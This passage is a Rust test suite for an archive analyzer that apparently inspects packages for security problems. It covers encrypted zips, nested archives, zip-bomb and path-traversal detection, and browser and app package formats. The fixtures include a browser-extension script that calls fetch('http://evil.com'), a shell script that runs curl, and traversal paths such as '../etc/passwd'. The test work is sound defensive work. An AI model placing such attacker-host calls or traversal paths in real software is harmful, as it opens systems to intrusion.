    let options =
        zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Stored);
    zip.start_file("dummy.txt", options).unwrap();
    zip.write_all(b"test").unwrap();
    zip.finish().unwrap();

    let result = analyzer.analyze(&zip_path);
    assert!(result.is_err());
    assert!(
        result
            .unwrap_err()
            .to_string()
            .contains("Maximum archive depth")
    );
}

#[test]
fn test_with_zip_passwords() {
    let passwords = vec!["pass1".to_string(), "pass2".to_string()];
    let analyzer = ArchiveAnalyzer::new().with_zip_passwords(passwords.clone());
    assert_eq!(&*analyzer.zip_passwords, passwords.as_slice());
}

#[test]
fn test_with_zip_passwords_empty_by_default() {
    let analyzer = ArchiveAnalyzer::new();
    assert!(analyzer.zip_passwords.is_empty());
}

#[test]
fn test_encrypted_zip_with_correct_password() {
    use zip::unstable::write::FileOptionsExt;
    use zip::write::SimpleFileOptions;

    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("encrypted.zip");

    // Create encrypted zip with password "secret"
    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options = SimpleFileOptions::default()
        .compression_method(zip::CompressionMethod::Stored)
        .with_deprecated_encryption(b"secret")
        .unwrap();
    zip.start_file("test.txt", options).unwrap();
    zip.write_all(b"hello world").unwrap();
    zip.finish().unwrap();

    // Analyze with correct password
    let analyzer = ArchiveAnalyzer::new().with_zip_passwords(vec!["secret".to_string()]);
    let result = analyzer.analyze(&zip_path);
    assert!(result.is_ok(), "Should decrypt with correct password");
}

#[test]
fn mixed_zip_preserves_readable_members_when_password_unknown() {
    use zip::write::SimpleFileOptions;
    let temp = tempfile::tempdir().unwrap();
    let zip_path = temp.path().join("mixed.zip");
    let mut writer = zip::ZipWriter::new(File::create(&zip_path).unwrap());
    let encrypted =
        SimpleFileOptions::default().with_aes_encryption(zip::AesMode::Aes256, "secret");
    writer.start_file("private.txt", encrypted).unwrap();
    writer.write_all(b"secret").unwrap();
    writer
        .start_file("instructions.txt", SimpleFileOptions::default())
        .unwrap();
    writer.write_all(b"readable instructions").unwrap();
    writer.finish().unwrap();
    let data = std::fs::read(&zip_path).unwrap();
    for passwords in [vec![], vec!["wrong".to_owned()]] {
        let output = tempfile::tempdir().unwrap();
        let result = super::zip::extract_zip_from_data(
            &data,
            output.path(),
            &ExtractionGuard::new(),
            &passwords,
        );
        assert!(result.is_err(), "the encrypted member must remain reported");
        assert_eq!(
            std::fs::read(output.path().join("instructions.txt")).unwrap(),
            b"readable instructions"
        );
        assert!(!output.path().join("private.txt").exists());
    }
}

/// A file and members named beneath it cannot both exist on disk. Whichever
/// comes first, the archive's other members must still be read.
#[test]
fn a_file_sharing_a_directory_name_does_not_end_extraction() {
    use zip::write::SimpleFileOptions;
    for names in [["a.dex/x.png", "a.dex"], ["a.dex", "a.dex/x.png"]] {
        let mut writer = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        for name in names.into_iter().chain(["after.txt"]) {
            writer
                .start_file(name, SimpleFileOptions::default())
                .unwrap();
            writer.write_all(name.as_bytes()).unwrap();
        }
        let data = writer.finish().unwrap().into_inner();
        let output = tempfile::tempdir().unwrap();
        super::zip::extract_zip_from_data(&data, output.path(), &ExtractionGuard::new(), &[])
            .unwrap();
        let read = |name: &str| std::fs::read(output.path().join(name)).ok();
        assert_eq!(read("after.txt").as_deref(), Some(&b"after.txt"[..]));
        assert_eq!(
            read("a.dex").or_else(|| read("a~2.dex")).as_deref(),
            Some(&b"a.dex"[..])
        );
    }
}

/// Encrypted filler beside a plaintext manifest must not cost the APK its
/// code, even when other members are named beneath `classes.dex/`.
#[test]
fn apk_with_encrypted_filler_keeps_its_dex_member() {
    use zip::write::SimpleFileOptions;
    let mut writer = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    let filler = SimpleFileOptions::default().with_aes_encryption(zip::AesMode::Aes256, "unknown");
    for (name, options) in [
        ("okhttp3/000/d.class", filler),
        ("classes.dex/x.png", SimpleFileOptions::default()),
        ("AndroidManifest.xml", SimpleFileOptions::default()),
        ("classes.dex", SimpleFileOptions::default()),
    ] {
        writer.start_file(name, options).unwrap();
        writer.write_all(b"dex\n035\0").unwrap();
    }
    let data = writer.finish().unwrap().into_inner();
    let temp = tempfile::tempdir().unwrap();
    let path = temp.path().join("filler.apk");
    std::fs::write(&path, data).unwrap();
    let report = ArchiveAnalyzer::new()
        .with_zip_passwords(vec!["infected".to_owned()])
        .analyze(&path)
        .unwrap();
    assert!(
        report.files.iter().any(|file| file.path == "classes.dex"),
        "{:?}",
        report.files.iter().map(|f| &f.path).collect::<Vec<_>>()
    );
}

#[test]
fn mixed_zip_detects_encrypted_member_after_first_ten() {
    use zip::write::SimpleFileOptions;
    let temp = tempfile::tempdir().unwrap();
    let zip_path = temp.path().join("mixed-late.zip");
    let mut writer = zip::ZipWriter::new(File::create(&zip_path).unwrap());
    for index in 0..11 {
        writer
            .start_file(format!("plain-{index}.txt"), SimpleFileOptions::default())
            .unwrap();
        writer.write_all(b"plain").unwrap();
    }
    let encrypted =
        SimpleFileOptions::default().with_aes_encryption(zip::AesMode::Aes256, "secret");
    writer.start_file("private.txt", encrypted).unwrap();
    writer.write_all(b"secret").unwrap();
    writer
        .start_file("after.txt", SimpleFileOptions::default())
        .unwrap();
    writer.write_all(b"after").unwrap();
    writer.finish().unwrap();
    let output = tempfile::tempdir().unwrap();
    let result = super::zip::extract_zip_from_data(
        &std::fs::read(zip_path).unwrap(),
        output.path(),
        &ExtractionGuard::new(),
        &[],
    );
    assert!(result.is_err());
    assert_eq!(
        std::fs::read(output.path().join("after.txt")).unwrap(),
        b"after"
    );
    assert!(!output.path().join("private.txt").exists());
}

#[test]
fn test_encrypted_zip_with_wrong_password() {
    use zip::write::SimpleFileOptions;

    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("encrypted.zip");

    // Create an AES-encrypted zip with password "secret". Unlike the
    // legacy ZipCrypto scheme (`with_deprecated_encryption`), whose
    // wrong-password rejection is only a probabilistic 1-byte check —
    // see the `zip` crate's own doc comment on `by_index_decrypt`, "This
    // function sometimes accepts wrong password... 1/256 chance" — AES
    // decryption is verified against an HMAC-SHA1 authentication code
    // covering the whole ciphertext, so a wrong password deterministically
    // fails instead of flaking.
    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options = SimpleFileOptions::default()
        .compression_method(zip::CompressionMethod::Stored)
        .with_aes_encryption(zip::AesMode::Aes256, "secret");
    zip.start_file("test.txt", options).unwrap();
    zip.write_all(b"hello world").unwrap();
    zip.finish().unwrap();

    // Analyze with wrong password
    // An encrypted archive is still analyzed: the central directory names the
    // member and flags it encrypted, and the failure says why it was not read.
    let analyzer = ArchiveAnalyzer::new().with_zip_passwords(vec!["wrongpass".to_string()]);
    let report = analyzer
        .analyze(&zip_path)
        .expect("encrypted archive keeps its listing");
    assert!(
        report
            .metadata
            .errors
            .iter()
            .any(|e| e.contains("tried 1 passwords")),
        "errors should record the failed password attempt: {:?}",
        report.metadata.errors
    );
    assert!(
        report
            .archive_contents
            .iter()
            .any(|entry| entry.path == "test.txt" && entry.encrypted),
        "listing should keep the encrypted member"
    );
}

#[test]
fn test_encrypted_zip_no_passwords_configured() {
    use zip::unstable::write::FileOptionsExt;
    use zip::write::SimpleFileOptions;

    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("encrypted.zip");

    // Create encrypted zip
    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options = SimpleFileOptions::default()
        .compression_method(zip::CompressionMethod::Stored)
        .with_deprecated_encryption(b"secret")
        .unwrap();
    zip.start_file("test.txt", options).unwrap();
    zip.write_all(b"hello world").unwrap();
    zip.finish().unwrap();

    // Analyze with no passwords (default): the member cannot be read, but the
    // archive still reports its encrypted listing and why extraction failed.
    let analyzer = ArchiveAnalyzer::new();
    let report = analyzer
        .analyze(&zip_path)
        .expect("encrypted archive keeps its listing");
    assert!(
        !report.metadata.errors.is_empty(),
        "errors should record why the member was not read"
    );
    assert!(
        report
            .archive_contents
            .iter()
            .any(|entry| entry.path == "test.txt" && entry.encrypted),
        "listing should keep the encrypted member"
    );
}

#[test]
fn test_mixed_zip_keeps_plaintext_when_password_is_unavailable() {
    use zip::write::SimpleFileOptions;

    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("mixed.zip");
    let mut zip = zip::ZipWriter::new(File::create(&zip_path).unwrap());
    let options = SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
    zip.start_file(
        "private.txt",
        options.with_aes_encryption(zip::AesMode::Aes256, "secret"),
    )
    .unwrap();
    zip.write_all(b"encrypted message").unwrap();
    zip.start_file("public.py", options).unwrap();
    zip.write_all(b"print('public message')\n").unwrap();
    zip.finish().unwrap();

    let analyzer = ArchiveAnalyzer::new().with_zip_passwords(vec!["wrong".to_string()]);
    let report = analyzer.analyze(&zip_path).unwrap();
    assert!(
        report
            .files
            .iter()
            .any(|entry| entry.path.ends_with("public.py"))
    );
    assert!(
        report
            .archive_contents
            .iter()
            .any(|entry| entry.path == "private.txt" && entry.encrypted)
    );
    assert!(
        report
            .metadata
            .errors
            .iter()
            .any(|error| error.contains("tried 1 passwords"))
    );
}

#[test]
fn test_encrypted_zip_multiple_passwords_finds_correct() {
    use zip::unstable::write::FileOptionsExt;
    use zip::write::SimpleFileOptions;

    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("encrypted.zip");

    // Create encrypted zip with password "correct"
    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options = SimpleFileOptions::default()
        .compression_method(zip::CompressionMethod::Stored)
        .with_deprecated_encryption(b"correct")
        .unwrap();
    zip.start_file("test.txt", options).unwrap();
    zip.write_all(b"hello world").unwrap();
    zip.finish().unwrap();

    // Analyze with multiple passwords, correct one is third
    let analyzer = ArchiveAnalyzer::new().with_zip_passwords(vec![
        "wrong1".to_string(),
        "wrong2".to_string(),
        "correct".to_string(),
        "wrong3".to_string(),
    ]);
    let result = analyzer.analyze(&zip_path);
    assert!(
        result.is_ok(),
        "Should find correct password among multiple"
    );
}

#[test]
fn test_unencrypted_zip_works_with_passwords_configured() {
    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("unencrypted.zip");

    // Create unencrypted zip
    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options =
        zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Stored);
    zip.start_file("test.txt", options).unwrap();
    zip.write_all(b"hello world").unwrap();
    zip.finish().unwrap();

    // Should work even with passwords configured
    let analyzer =
        ArchiveAnalyzer::new().with_zip_passwords(vec!["pass1".to_string(), "pass2".to_string()]);
    let result = analyzer.analyze(&zip_path);
    assert!(
        result.is_ok(),
        "Unencrypted zip should work with passwords configured"
    );
}

#[test]
fn test_extract_zip_with_password_helper() {
    use std::io::Write;
    use zip::unstable::write::FileOptionsExt;
    use zip::write::SimpleFileOptions;

    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("encrypted.zip");
    let extract_dir = temp_dir.path().join("extracted");
    fs::create_dir_all(&extract_dir).unwrap();

    // Create encrypted zip
    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options = SimpleFileOptions::default()
        .compression_method(zip::CompressionMethod::Stored)
        .with_deprecated_encryption(b"testpass")
        .unwrap();
    zip.start_file("data.txt", options).unwrap();
    zip.write_all(b"secret data").unwrap();
    zip.finish().unwrap();

    // Test the extract helper directly
    let _analyzer = ArchiveAnalyzer::new();
    let guard = ExtractionGuard::new();
    let file = File::open(&zip_path).unwrap();
    let mut archive = zip::ZipArchive::new(file).unwrap();

    let result = super::zip::extract_zip_entries_safe(
        &mut archive,
        &extract_dir,
        Some(b"testpass"),
        &guard,
        false,
    );
    assert!(result.is_ok(), "Should extract with correct password");

    // Verify file was extracted
    let extracted_file = extract_dir.join("data.txt");
    assert!(extracted_file.exists(), "Extracted file should exist");
    let bytes = fs::read(&extracted_file).unwrap();
    let content = String::from_utf8_lossy(&bytes);
    assert_eq!(content, "secret data");
}

#[test]
fn test_path_traversal_detection() {
    // Test that path traversal attempts are detected
    assert!(sanitize_entry_path("../etc/passwd", Path::new("/tmp/test")).is_none());
    assert!(sanitize_entry_path("foo/../../etc/passwd", Path::new("/tmp/test")).is_none());
    assert!(sanitize_entry_path("/etc/passwd", Path::new("/tmp/test")).is_none());

    // Valid paths should work
    assert!(sanitize_entry_path("foo/bar.txt", Path::new("/tmp/test")).is_some());
    assert!(sanitize_entry_path("./foo/bar.txt", Path::new("/tmp/test")).is_some());
}

#[test]
fn member_limit_is_recorded_beside_unsafe_entries() {
    let mut report = AnalysisReport::new(TargetInfo::default());
    push_archive_hostile_findings(
        &mut report,
        vec![
            HostileArchiveReason::ExcessiveFileCount(MAX_FILE_COUNT + 1),
            HostileArchiveReason::PathTraversal("../outside.txt".to_string()),
        ],
        Path::new("renamed.zip"),
        "archive_analyzer",
        false,
    );
    assert_eq!(
        guard_metric(&report, "archive.guard.member_limit_reached"),
        Some((MAX_FILE_COUNT + 1) as f64)
    );
    assert_eq!(guard_recorded(&report, "path_traversals"), 1);
}

/// The shape of npm packages seen in production: a leading `package`
/// directory header whose size field is all NULs. The `tar` crate alone stops
/// at that header, so before `tar_repair` the analysis failed with
/// "numeric field was not a number:  when getting size for package" and no
/// member was analyzed.
#[test]
fn blank_tar_size_field_still_analyzes_every_member() {
    let mut tar = Vec::new();
    for (name, flag, body) in [
        ("package", tar::EntryType::Directory, &b""[..]),
        (
            "package/package.json",
            tar::EntryType::Regular,
            &b"{\"name\":\"blank-size\"}\n"[..],
        ),
        (
            "package/index.js",
            tar::EntryType::Regular,
            &b"module.exports = 1;\n"[..],
        ),
    ] {
        let mut header = tar::Header::new_ustar();
        header.set_path(name).unwrap();
        header.set_entry_type(flag);
        header.set_mode(0o644);
        header.set_size(body.len() as u64);
        if flag == tar::EntryType::Directory {
            header.as_old_mut().size = [0; 12];
        }
        header.set_cksum();
        tar.extend_from_slice(header.as_bytes());
        tar.extend_from_slice(body);
        tar.resize(tar.len().next_multiple_of(512), 0);
    }
    tar.extend_from_slice(&[0; 1024]);

    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("blank-size-0.0.0.tgz");
    let mut gz = flate2::write::GzEncoder::new(File::create(&path).unwrap(), Default::default());
    gz.write_all(&tar).unwrap();
    gz.finish().unwrap();

    let report = ArchiveAnalyzer::new()
        .with_capability_mapper(CapabilityMapper::empty())
        .analyze(&path)
        .unwrap();
    let mut members: Vec<_> = report.files.iter().map(|f| f.path.as_str()).collect();
    members.sort_unstable();
    assert_eq!(members, ["package/index.js", "package/package.json"]);
    assert_eq!(
        guard_metric(&report, "archive.guard.blank_size_headers"),
        Some(1.0)
    );
    assert!(
        !report
            .analysis_gaps
            .contains(crate::types::AnalysisGap::ExtractionPartial),
        "every member was read; the analysis is not partial"
    );
}

#[test]
fn test_extraction_guard_limits() {
    let guard = ExtractionGuard::new();

    // File count tracking
    for _ in 0..MAX_FILE_COUNT {
        assert!(guard.check_file_count());
    }
    assert!(!guard.check_file_count()); // Should fail on next

    // Verify hostile reason was recorded
    let reasons = guard.take_reasons();
    assert!(
        reasons
            .iter()
            .any(|r| matches!(r, HostileArchiveReason::ExcessiveFileCount(_)))
    );
}

#[test]
fn test_compression_ratio_detection() {
    let guard = ExtractionGuard::new();

    // Normal ratio should pass
    assert!(guard.check_compression_ratio(1000, 2000)); // 2:1

    // Suspicious ratio above the minimum material expansion size should fail
    assert!(!guard.check_compression_ratio(100, 300_000_000)); // 3_000_000:1

    let reasons = guard.take_reasons();
    assert!(
        reasons
            .iter()
            .any(|r| matches!(r, HostileArchiveReason::ZipBomb { .. }))
    );
}
#[test]
fn test_nested_archive_zip_containing_tar_gz() {
    use flate2::Compression;
    use flate2::write::GzEncoder;
    use tar::Builder;

    let temp_dir = tempfile::tempdir().unwrap();
    let outer_zip_path = temp_dir.path().join("outer.zip");

    // Create inner.tar.gz with a shell script
    let inner_tar_gz_data = {
        let mut tar_data = Vec::new();
        {
            let enc = GzEncoder::new(&mut tar_data, Compression::default());
            let mut tar_builder = Builder::new(enc);

            // Add a shell script
            let script_content = b"#!/bin/sh\necho hello\ncurl http://example.com";
            let mut header = tar::Header::new_gnu();
            header.set_path("script.sh").unwrap();
            header.set_size(script_content.len() as u64);
            header.set_mode(0o755);
            header.set_cksum();
            tar_builder.append(&header, &script_content[..]).unwrap();
            tar_builder.finish().unwrap();
        }
        tar_data
    };

    // Create outer.zip containing inner.tar.gz
    {
        let file = File::create(&outer_zip_path).unwrap();
        let mut zip = zip::ZipWriter::new(file);
        let options = zip::write::FileOptions::<()>::default()
            .compression_method(zip::CompressionMethod::Stored);
        zip.start_file("inner.tar.gz", options).unwrap();
        std::io::Write::write_all(&mut zip, &inner_tar_gz_data).unwrap();
        zip.finish().unwrap();
    }

    // Analyze the nested archive
    let analyzer = ArchiveAnalyzer::new();
    let result = analyzer.analyze(&outer_zip_path);
    assert!(result.is_ok(), "Should analyze nested archive");

    let report = result.unwrap();

    // Check archive_contents includes both inner.tar.gz and nested file
    assert!(
        !report.archive_contents.is_empty(),
        "Should have archive_contents"
    );

    // Should have entry for inner.tar.gz
    let has_inner = report
        .archive_contents
        .iter()
        .any(|e| e.path == "inner.tar.gz");
    assert!(has_inner, "Should have inner.tar.gz entry");

    // Should have entry for nested script with ! separator
    let has_nested = report
        .archive_contents
        .iter()
        .any(|e| e.path == "inner.tar.gz!script.sh");
    assert!(
        has_nested,
        "Should have nested entry with ! separator: {:?}",
        report.archive_contents
    );
}

#[test]
fn nested_rar_uses_bundled_password_without_cross_archive_cache_leakage() {
    let dir = tempfile::tempdir().unwrap();
    let fixture = std::fs::read(
        Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("tests/fixtures/rar-password/test_read_format_rar_encryption_header.rar"),
    )
    .unwrap();
    let make_zip = |name: &str, password: &str| {
        let path = dir.path().join(name);
        let mut zip = zip::ZipWriter::new(File::create(&path).unwrap());
        let options = zip::write::FileOptions::<()>::default()
            .compression_method(zip::CompressionMethod::Stored);
        // The password follows the nested archive; entry order must not matter.
        zip.start_file("inner.rar", options).unwrap();
        std::io::Write::write_all(&mut zip, &fixture).unwrap();
        zip.start_file("pass.txt", options).unwrap();
        std::io::Write::write_all(&mut zip, password.as_bytes()).unwrap();
        zip.finish().unwrap();
        path
    };
    let wrong = make_zip("wrong.zip", "incorrect");
    let correct = make_zip("correct.zip", "12345678");
    let contains_nested_file = |path: &Path| {
        ArchiveAnalyzer::new()
            .with_analysis_options(Arc::new(crate::AnalysisOptions::default()))
            .analyze(path)
            .unwrap()
            .archive_contents
            .iter()
            .any(|entry| entry.path == "inner.rar!foo.txt")
    };
    assert!(!contains_nested_file(&wrong));
    assert!(contains_nested_file(&correct));
    assert!(!contains_nested_file(&wrong));
}

#[test]
fn test_archive_member_metadata_captured() {
    use flate2::Compression;
    use flate2::write::GzEncoder;
    use tar::Builder;

    let temp_dir = tempfile::tempdir().unwrap();
    let outer_zip_path = temp_dir.path().join("outer.zip");

    // tar.gz containing one file with explicit mode + mtime
    let inner_tar_gz_data = {
        let mut tar_data = Vec::new();
        {
            let enc = GzEncoder::new(&mut tar_data, Compression::default());
            let mut tar_builder = Builder::new(enc);
            let content = b"#!/bin/sh\necho hi";
            let mut header = tar::Header::new_gnu();
            header.set_path("payload.sh").unwrap();
            header.set_size(content.len() as u64);
            header.set_mode(0o755);
            header.set_mtime(1_700_000_000);
            header.set_uid(1000);
            header.set_gid(1000);
            header.set_username("alice").unwrap();
            header.set_groupname("staff").unwrap();
            header.set_cksum();
            tar_builder.append(&header, &content[..]).unwrap();
            tar_builder.finish().unwrap();
        }
        tar_data
    };

    // ZIP wrapping the tar.gz, Stored compression so we can assert it.
    {
        let file = File::create(&outer_zip_path).unwrap();
        let mut zip = zip::ZipWriter::new(file);
        let options = zip::write::FileOptions::<()>::default()
            .compression_method(zip::CompressionMethod::Stored);
        zip.start_file("inner.tar.gz", options).unwrap();
        std::io::Write::write_all(&mut zip, &inner_tar_gz_data).unwrap();
        zip.finish().unwrap();
    }

    let report = ArchiveAnalyzer::new().analyze(&outer_zip_path).unwrap();

    let outer = report
        .archive_contents
        .iter()
        .find(|e| e.path == "inner.tar.gz")
        .expect("outer ZIP member missing");
    assert_eq!(
        outer.compression_method.as_deref(),
        Some("stored"),
        "ZIP compression_method should be 'stored' for the outer entry"
    );
    assert_eq!(outer.entry_type.as_deref(), Some("regular"));

    let inner = report
        .archive_contents
        .iter()
        .find(|e| e.path == "inner.tar.gz!payload.sh")
        .expect("nested tar member missing");
    assert_eq!(inner.entry_type.as_deref(), Some("regular"));
}

#[test]
fn test_nested_archive_path_format() {
    let analyzer = ArchiveAnalyzer::new();

    // Test format_entry_path without prefix
    assert_eq!(analyzer.format_entry_path("file.txt"), "file.txt");

    // Test format_evidence_location without prefix
    assert_eq!(
        analyzer.format_evidence_location("file.txt"),
        "archive:file.txt"
    );

    // Test with prefix
    let nested_analyzer = ArchiveAnalyzer::new().with_archive_prefix("inner.zip".to_string());
    assert_eq!(
        nested_analyzer.format_entry_path("file.txt"),
        "inner.zip!file.txt"
    );
    assert_eq!(
        nested_analyzer.format_evidence_location("file.txt"),
        "archive:inner.zip!file.txt"
    );
}

#[test]
fn test_nested_archive_max_depth() {
    // Create analyzer at max depth
    let at_max = ArchiveAnalyzer::new().with_depth(3);
    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("test.zip");

    let file = File::create(&zip_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options =
        zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Stored);
    zip.start_file("test.txt", options).unwrap();
    std::io::Write::write_all(&mut zip, b"hello").unwrap();
    zip.finish().unwrap();

    // Should fail because we're at max depth
    let result = at_max.analyze(&zip_path);
    assert!(result.is_err(), "Should fail at max depth");
    assert!(
        result
            .unwrap_err()
            .to_string()
            .contains("Maximum archive depth"),
        "Error should mention depth"
    );
}

/// A caller that asked hears each member's type once per member, as its
/// record names it, and a caller that did not ask is analyzed the same.
#[test]
fn member_types_are_named_once_per_member() {
    let temp_dir = tempfile::tempdir().unwrap();
    let zip_path = temp_dir.path().join("mixed.zip");
    let mut zip = zip::ZipWriter::new(File::create(&zip_path).unwrap());
    let stored =
        zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Stored);
    for (name, body) in [
        ("a.py", "import os\nprint(os.getcwd())\n"),
        ("b.py", "import sys\nprint(sys.argv)\n"),
        ("run.sh", "#!/bin/sh\necho hello\n"),
    ] {
        zip.start_file(name, stored).unwrap();
        zip.write_all(body.as_bytes()).unwrap();
    }
    zip.finish().unwrap();

    let named = Arc::new(std::sync::Mutex::new(Vec::new()));
    let options = crate::AnalysisOptions {
        member_types: Some(crate::MemberTypes(Arc::new({
            let named = Arc::clone(&named);
            move |file_type| named.lock().unwrap().push(file_type.to_owned())
        }))),
        ..Default::default()
    };
    let told = ArchiveAnalyzer::new()
        .with_analysis_options(Arc::new(options))
        .analyze(&zip_path)
        .unwrap();
    let mut named = named.lock().unwrap().clone();
    named.sort();
    assert_eq!(named, ["python", "python", "shell"]);

    let untold = ArchiveAnalyzer::new().analyze(&zip_path).unwrap();
    assert_eq!(told.findings.len(), untold.findings.len());
    assert_eq!(told.archive_contents.len(), untold.archive_contents.len());
}

// =========================================================================
// Extraction tests for new archive formats
// =========================================================================

#[test]
fn test_extract_vsix() {
    // Create a VSIX (VS Code extension) with typical content
    let temp_dir = tempfile::tempdir().unwrap();
    let vsix_path = temp_dir.path().join("extension.vsix");

    let file = File::create(&vsix_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options = zip::write::FileOptions::<()>::default()
        .compression_method(zip::CompressionMethod::Deflated);

    // Add typical VSIX files
    zip.start_file("extension.vsixmanifest", options).unwrap();
    std::io::Write::write_all(&mut zip, b"<?xml version=\"1.0\"?>").unwrap();

    zip.start_file("package.json", options).unwrap();
    std::io::Write::write_all(&mut zip, b"{\"name\": \"test-extension\"}").unwrap();

    zip.start_file("extension/index.js", options).unwrap();
    std::io::Write::write_all(&mut zip, b"console.log('malicious code');").unwrap();

    zip.finish().unwrap();

    // Analyze the VSIX
    let analyzer = ArchiveAnalyzer::new();
    let result = analyzer.analyze(&vsix_path);

    assert!(result.is_ok());
    let report = result.unwrap();
    // A `.vsix` now carries its own ecosystem type (still extracted as a zip).
    assert_eq!(report.target.file_type, "vsix");
    assert!(!report.archive_contents.is_empty());

    // Verify files were extracted and analyzed
    assert!(
        report
            .archive_contents
            .iter()
            .any(|e| e.path.contains("package.json"))
    );
    assert!(
        report
            .archive_contents
            .iter()
            .any(|e| e.path.contains("index.js"))
    );
}

#[test]
fn test_extract_xpi() {
    // Create an XPI (Firefox extension)
    let temp_dir = tempfile::tempdir().unwrap();
    let xpi_path = temp_dir.path().join("addon.xpi");

    let file = File::create(&xpi_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options = zip::write::FileOptions::<()>::default()
        .compression_method(zip::CompressionMethod::Deflated);

    zip.start_file("manifest.json", options).unwrap();
    std::io::Write::write_all(&mut zip, b"{\"manifest_version\": 2}").unwrap();

    zip.start_file("background.js", options).unwrap();
    std::io::Write::write_all(&mut zip, b"// suspicious script\nfetch('http://evil.com');")
        .unwrap();

    zip.finish().unwrap();

    let analyzer = ArchiveAnalyzer::new();
    let result = analyzer.analyze(&xpi_path);

    assert!(result.is_ok());
    let report = result.unwrap();
    assert!(!report.archive_contents.is_empty());
    assert!(
        report
            .archive_contents
            .iter()
            .any(|e| e.path.contains("background.js"))
    );
}

#[test]
fn test_extract_ipa() {
    // Create an IPA (iOS app)
    let temp_dir = tempfile::tempdir().unwrap();
    let ipa_path = temp_dir.path().join("app.ipa");

    let file = File::create(&ipa_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options = zip::write::FileOptions::<()>::default()
        .compression_method(zip::CompressionMethod::Deflated);

    zip.start_file("Payload/App.app/Info.plist", options)
        .unwrap();
    std::io::Write::write_all(&mut zip, b"<?xml version=\"1.0\"?>").unwrap();

    zip.start_file("Payload/App.app/executable", options)
        .unwrap();
    std::io::Write::write_all(&mut zip, b"\x00\x00\x00\x00").unwrap();

    zip.finish().unwrap();

    let analyzer = ArchiveAnalyzer::new();
    let result = analyzer.analyze(&ipa_path);

    assert!(result.is_ok());
    let report = result.unwrap();
    assert!(
        report
            .archive_contents
            .iter()
            .any(|e| e.path.contains("Info.plist"))
    );
}

#[test]
fn test_extract_epub() {
    // Create an EPUB (eBook)
    let temp_dir = tempfile::tempdir().unwrap();
    let epub_path = temp_dir.path().join("book.epub");

    let file = File::create(&epub_path).unwrap();
    let mut zip = zip::ZipWriter::new(file);
    let options =
        zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Stored);

    // EPUB requires specific structure
    zip.start_file("mimetype", options).unwrap();
    std::io::Write::write_all(&mut zip, b"application/epub+zip").unwrap();

    zip.start_file("META-INF/container.xml", options).unwrap();
    std::io::Write::write_all(&mut zip, b"<?xml version=\"1.0\"?>").unwrap();

    zip.start_file("OEBPS/content.opf", options).unwrap();
    std::io::Write::write_all(&mut zip, b"<?xml version=\"1.0\"?>").unwrap();

    zip.finish().unwrap();

    let analyzer = ArchiveAnalyzer::new();
    let result = analyzer.analyze(&epub_path);

    assert!(result.is_ok());
    let report = result.unwrap();
    assert!(report.archive_contents.iter().any(|e| e.path == "mimetype"));
}

#[test]
fn test_extract_crx() {
    // Create a CRX (Chrome extension) - ZIP with special header
    let temp_dir = tempfile::tempdir().unwrap();
    let crx_path = temp_dir.path().join("extension.crx");

    // Create a ZIP first
    let zip_data = {
        let mut buf = Vec::new();
        let mut zip = zip::ZipWriter::new(Cursor::new(&mut buf));
        let options = zip::write::FileOptions::<()>::default();

        zip.start_file("manifest.json", options).unwrap();
        std::io::Write::write_all(&mut zip, b"{\"manifest_version\": 3}").unwrap();

        zip.start_file("background.js", options).unwrap();
        std::io::Write::write_all(&mut zip, b"console.log('loaded');").unwrap();

        zip.finish().unwrap();
        buf
    };

    // Write CRX file with header (CRX2 format)
    let mut crx_file = File::create(&crx_path).unwrap();

    // CRX2 header: "Cr24" + version=2 (4) + pubkey_len (4) + sig_len (4)
    std::io::Write::write_all(&mut crx_file, b"Cr24").unwrap(); // Magic
    std::io::Write::write_all(&mut crx_file, &2u32.to_le_bytes()).unwrap(); // Version
    std::io::Write::write_all(&mut crx_file, &32u32.to_le_bytes()).unwrap(); // Pubkey len
    std::io::Write::write_all(&mut crx_file, &64u32.to_le_bytes()).unwrap(); // Sig len

    // Fake public key (32 bytes)
    std::io::Write::write_all(&mut crx_file, &[0u8; 32]).unwrap();

    // Fake signature (64 bytes)
    std::io::Write::write_all(&mut crx_file, &[0u8; 64]).unwrap();

    // ZIP data
    std::io::Write::write_all(&mut crx_file, &zip_data).unwrap();

    // Analyze the CRX
    let analyzer = ArchiveAnalyzer::new();
    let result = analyzer.analyze(&crx_path);

    assert!(result.is_ok());
    let report = result.unwrap();
    assert_eq!(report.target.file_type, "crx");
    assert!(!report.archive_contents.is_empty());
    assert!(
        report
            .archive_contents
            .iter()
            .any(|e| e.path.contains("manifest.json"))
    );
    assert!(
        report
            .metadata
            .tools_used
            .iter()
            .any(|t| t == "in_memory_zip"),
        "small CRX archives should use the in-memory ZIP member path"
    );
}

#[test]
fn test_vsix_path_traversal_protection() {
    // Create a malicious VSIX with path traversal attempt
